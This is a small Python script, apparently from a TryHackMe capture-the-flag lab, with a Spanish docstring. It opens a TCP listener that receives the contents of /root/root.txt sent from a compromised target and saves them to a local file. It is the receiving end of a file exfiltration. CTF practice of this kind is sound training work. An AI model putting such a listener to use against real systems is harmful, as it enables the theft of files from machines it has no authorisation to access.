"""Listener TCP simple para recibir el contenido de /root/root.txt (Task 11)."""
import socket, sys, threading

HOST = '0.0.0.0'
PORT = int(sys.argv[1]) if len(sys.argv) > 1 else 8080

srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
srv.bind((HOST, PORT))
srv.listen(1)
print(f'[*] Listener en {HOST}:{PORT}', flush=True)

conn, addr = srv.accept()
print(f'[*] Conexión desde {addr}', flush=True)
data = b''
while True:
    chunk = conn.recv(4096)
    if not chunk:
        break
    data += chunk
conn.close()
srv.close()
print('=== CONTENIDO RECIBIDO ===')
print(data.decode('utf-8', 'replace'), flush=True)
print('=== FIN ===')
open('C:\\Users\\pente\\Documents\\Github\\Github_Apuromafo\\ctf\\Tryhackme\\Room and Challenges\\02 Level Medium\\Hackback2_pendiente\\Task11_Jack_and_The_ELK_Stalk\\root.txt.received','wb').write(data)
